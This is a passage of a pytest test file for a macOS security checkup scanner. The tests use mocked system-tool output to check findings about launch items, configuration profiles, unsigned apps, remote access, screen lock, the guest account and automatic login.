    assert f.severity == Severity.LOW and f.evidence["disabled"] is True


def test_signature_checks_are_capped(tree):
    for i in range(3):
        tree.file(f"/opt/example/tool{i}")
        tree.launch_item("/Library/LaunchAgents", f"com.example.tool{i}", program=f"/opt/example/tool{i}")
    runner = healthy_mac()
    result = scan(tree, runner, max_codesign=2)
    assert len(runner.called("codesign")) == 2
    assert result.notes == ["Only the first 2 startup programs were checked for a valid signature"]


def test_login_items_need_an_administrator(tree):
    runner = healthy_mac()
    result = scan(tree, runner, btm=False)
    assert result.notes == ["Login items weren't listed because that needs an administrator; startup agents "
                            "and daemons were still checked"]
    assert result.status == SourceStatus.PARTIAL and not runner.called("sfltool")
    result = scan(tree, healthy_mac().set(("sfltool", "dumpbtm"), failed(1, "Error: requires root\n")))
    assert result.notes == ["Couldn't list login items; startup agents and daemons were still checked"]


def test_login_items_in_unusual_folders(tree):
    runner = healthy_mac().set(("sfltool", "dumpbtm"), BTM_HIDDEN_ITEM)
    result = scan(tree, runner)
    f = only(result, "suspicious_launch_item")
    assert (f.key, f.severity, f.evidence["program"], f.evidence["reasons"]) == (
        "com.hidden.helper", Severity.MEDIUM, "~/.cache/.helper/helper", ["hidden_path"])
    assert result.stats["login_items"] == 3 and result.stats["login_items_enabled"] == 2
    assert runner.timeout_for("sfltool") == 30
    # The same item found as a launch agent is reported once, with its property list.
    tree.file(f"{HOME}/.cache/.helper/helper")
    tree.launch_item(f"{HOME}/Library/LaunchAgents", "com.hidden.helper",
                     program=f"{HOME}/.cache/.helper/helper")
    f = only(scan(tree, runner), "suspicious_launch_item")
    assert f.evidence["plist"] == "~/Library/LaunchAgents/com.hidden.helper.plist"


def test_profiles_on_a_personal_mac_are_flagged(tree):
    result = scan(tree, healthy_mac().set(("profiles", "list"), TWO_PROFILES))
    f = only(result, "configuration_profiles_installed")
    assert f.title == "2 configuration profiles are installed on this Mac"
    assert f.evidence == {"count": 2, "profiles": ["com.example.proxy", "com.example.rootca"]}
    assert f.remediation.url == PROFILES_URL


def test_profiles_on_a_managed_mac_are_only_a_note(tree):
    runner = healthy_mac().set(("profiles", "status", "-type", "enrollment"), ENROLLED) \
        .set(("profiles", "list"), TWO_PROFILES)
    result = scan(tree, runner)
    assert result.findings == [] and result.status == SourceStatus.OK
    assert result.notes == ["This Mac is managed by an organization (MDM), so its configuration profiles "
                            "weren't flagged"]
    assert "mdm.example.com" not in json.dumps(result.to_dict())
    result = scan(tree, healthy_mac().set(("profiles", "list"), failed(1, "profiles: command failed\n")))
    assert result.notes == ["Couldn't read the configuration profiles on this Mac"]


def test_unsigned_apps(tree):
    tree.app("/Applications", "Editor", "com.example.editor")
    tree.app("/Applications", "Cracked Tool", "com.example.cracked")
    tree.app("/Applications", "Old Utility")  # no Info.plist: the node id falls back to a hash
    tree.app(f"{HOME}/Applications", "Home App", "com.example.home")
    tree.path("/Applications/Utilities").mkdir()
    runner = healthy_mac().set(("spctl", "--assess"), spctl_assess(
        {"Cracked Tool.app": "no usable signature", "Old Utility.app": "Unnotarized Developer ID"}))
    result = scan(tree, runner)
    f = only(result, "unsigned_apps")
    assert (f.title, f.severity) == ("2 apps aren't signed or checked by Apple", Severity.MEDIUM)
    assert f.evidence == {"count": 2, "apps": ["Cracked Tool", "Old Utility"], "unsigned": 1,
                          "unnotarized": 1, "assessed": 4}
    apps = {n.label: n for n in result.nodes if n.type == NodeType.APP}
    assert (apps["Cracked Tool"].id, apps["Cracked Tool"].attrs) == ("app:com.example.cracked",
                                                                     {"signature": "unsigned"})
    assert re.fullmatch(r"app:[0-9a-f]{16}", apps["Old Utility"].id)
    assert [argv[-1] for argv in runner.called("spctl", "--assess")] == [
        "/Applications/Cracked Tool.app", "/Applications/Editor.app", "/Applications/Old Utility.app",
        f"{HOME}/Applications/Home App.app"]
    assert runner.timeout_for("spctl", "--assess") == 10
    assert (result.stats["apps_assessed"], result.stats["apps_rejected"]) == (4, 2)


def test_only_unnotarized_apps_are_low(tree):
    tree.app("/Applications", "Old Utility")
    assess = spctl_assess({"Old Utility.app": "Unnotarized Developer ID"})
    runner = healthy_mac().set(("spctl", "--assess"), assess)
    f = only(scan(tree, runner), "unsigned_apps")
    assert (f.title, f.severity) == ("1 app isn't signed or checked by Apple", Severity.LOW)


def test_app_checks_skip_when_gatekeeper_is_off(tree):
    tree.app("/Applications", "Editor")
    runner = healthy_mac().set(("spctl", "--status"), GATEKEEPER_OFF)
    result = scan(tree, runner)
    assert "Apps weren't checked for valid signatures because app checks (Gatekeeper) are off" in result.notes
    assert not runner.called("spctl", "--assess")


def test_app_checks_are_capped_by_count_and_time(tree):
    tree.app("/Applications", "A Store App", app_store=True)  # checked last, so the cap drops it
    for i in range(2):
        tree.app("/Applications", f"App{i}")
    runner = healthy_mac()
    result = scan(tree, runner, max_apps=2)
    assert [argv[-1] for argv in runner.called("spctl", "--assess")] == ["/Applications/App0.app",
                                                                         "/Applications/App1.app"]
    assert result.notes == ["Only the first 2 of 3 apps were checked for a valid signature"]
    runner = healthy_mac()
    ticking = itertools.count(NOW, 100)  # each clock reading is 100 s later
    result = scan(tree, runner, clock=lambda: next(ticking), app_time_budget=150)
    assert len(runner.called("spctl", "--assess")) == 1
    assert result.notes == ["App signature checks hit their time limit; 2 apps weren't checked"]


def test_remote_access(tree):
    ssh = healthy_mac().set(("launchctl", "print-disabled", "system"),
                            launchctl_disabled({"com.openssh.sshd": True}))
    assert [f.exposure_type for f in scan(tree, ssh).findings] == ["remote_login_on"]
    legacy = healthy_mac().set(("launchctl", "print-disabled", "system"),
                               launchctl_disabled({"com.apple.screensharing": True}, legacy=True))
    f = only(scan(tree, legacy), "screen_sharing_on")
    assert f.severity == Severity.MEDIUM and f.remediation.effort == Effort.LOW


@pytest.mark.parametrize("delay,expected", [
    ("off", ("screen_lock_off", Severity.MEDIUM,
             "Your Mac doesn't ask for a password after sleep or the screen saver")),
    ("3600 seconds", ("screen_lock_delay_long", Severity.LOW,
                      "Your Mac waits 1 hour before asking for a password")),
    ("900 seconds", ("screen_lock_delay_long", Severity.LOW,
                     "Your Mac waits 15 minutes before asking for a password")),
    ("300 seconds", None),
])
def test_screen_lock(tree, delay, expected):
    result = scan(tree, healthy_mac().set(("sysadminctl", "-screenLock", "status"), screen_lock(delay)))
    found = [(f.exposure_type, f.severity, f.title) for f in result.findings]
    assert found == ([expected] if expected else [])


def test_guest_account_and_automatic_login(tree):
    guest = healthy_mac().set(("defaults", "read", LW, "GuestEnabled"), defaults_value("1"))
    assert only(scan(tree, guest), "guest_account_on").severity == Severity.LOW
    auto = healthy_mac().set(("fdesetup", "status"), FILEVAULT_OFF) \
        .set(("defaults", "read", LW, "autoLoginUser"), defaults_value(USERNAME))
    f = only(scan(tree, auto), "auto_login_on")  # scan() checks the user name is kept nowhere
    assert f.severity == Severity.HIGH and f.evidence == {"auto_login": True}
    # FileVault on means macOS ignores automatic login.
    configured = healthy_mac().set(("defaults", "read", LW, "autoLoginUser"), defaults_value(USERNAME))
    result = scan(tree, configured)
    assert result.findings == [] and result.nodes[0].attrs["auto_login"] is False
